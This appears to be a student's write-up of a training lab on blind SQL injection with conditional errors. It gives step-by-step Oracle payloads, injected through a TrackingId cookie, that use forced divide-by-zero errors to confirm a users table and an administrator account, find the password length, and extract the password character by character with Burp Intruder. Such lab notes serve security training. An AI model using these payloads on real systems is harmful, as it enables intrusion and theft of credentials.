## Lab 11: Blind SQL injection with conditional errors
Goal is to use `SQL syntax errors` as a hint to infer valid data conditions, while still preserving valid `SQL syntax` 

### Steps
1) `TrackingId=xyz'||(SELECT '' FROM not-a-real-table)||'` returns an error. Not because of invaild `SQL` code, but because table does not exist.

2) Subsequently, trying 1 query with valid syntax to validate what was learned so far: 
```sql
TrackingId=xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||'
``` 
This should return a page without anything in particular. If so, it means that `users` table exists.

3) Conditional testing
```sql
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```
An error message indicates success, since a division by zero is not a valid operation. We have now control over the conditions. We can verify it by running:
```sql
TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```
No error should appear.

5) Does user `administrator` exist?
```sql
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'

```

6) Determine password length
```sql
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

7) User **Burp Intruder** to find out password matches.
```sql
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

8) Repeat for all character positions.
```sql
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,2,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```